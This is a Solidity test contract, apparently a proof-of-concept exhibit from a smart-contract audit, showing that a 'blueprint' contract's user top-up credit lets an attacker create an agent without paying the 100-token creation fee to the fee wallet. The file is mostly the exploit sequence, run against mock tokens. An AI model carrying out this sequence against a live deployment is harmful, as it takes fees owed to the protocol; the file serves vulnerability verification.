// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9102_L01_r3 is ExhibitHarness {
    address feeWallet = address(0x7D8be0Dd8915E3511fFDDABDD631812be824f578);

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 10e18);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _setup();

        address attacker = makeAddr("attacker");
        _attacker(attacker);
        _victim(feeWallet);
        _protocol(address(blueprint));

        // Attacker has enough principal to cover both topUp and the create-agent cost,
        // so the createAgentWithToken call itself cannot revert on balance.
        mockToken.mint(attacker, 2000e18);

        uint256 feeBalBefore = mockToken.balanceOf(feeWallet);

        vm.startPrank(attacker);
        mockToken.approve(address(blueprint), type(uint256).max);
        blueprint.userTopUp(address(mockToken), 1000e18);

        bytes32 pid = keccak256("attacker-project");
        bytes32 reqId = blueprint.createAgentWithToken(
            pid, "proposal", address(0), "https://server.crestal.network", address(mockToken)
        );
        vm.stopPrank();

        assertTrue(reqId != 0, "agent creation failed");

        // Harmful outcome claimed: the inflated userTopUpMp credit covers the create-agent
        // cost, so the fee wallet receives ONLY the topUp (1000e18) and NOT the extra 100e18.
        // If the vulnerability does not exist, the fee wallet receives 1100e18 and this fails.
        assertEq(
            mockToken.balanceOf(feeWallet) - feeBalBefore,
            1000e18,
            "fee wallet received topUp + cost: userTopUpMp does NOT cover agent-creation fees"
        );
    }
}
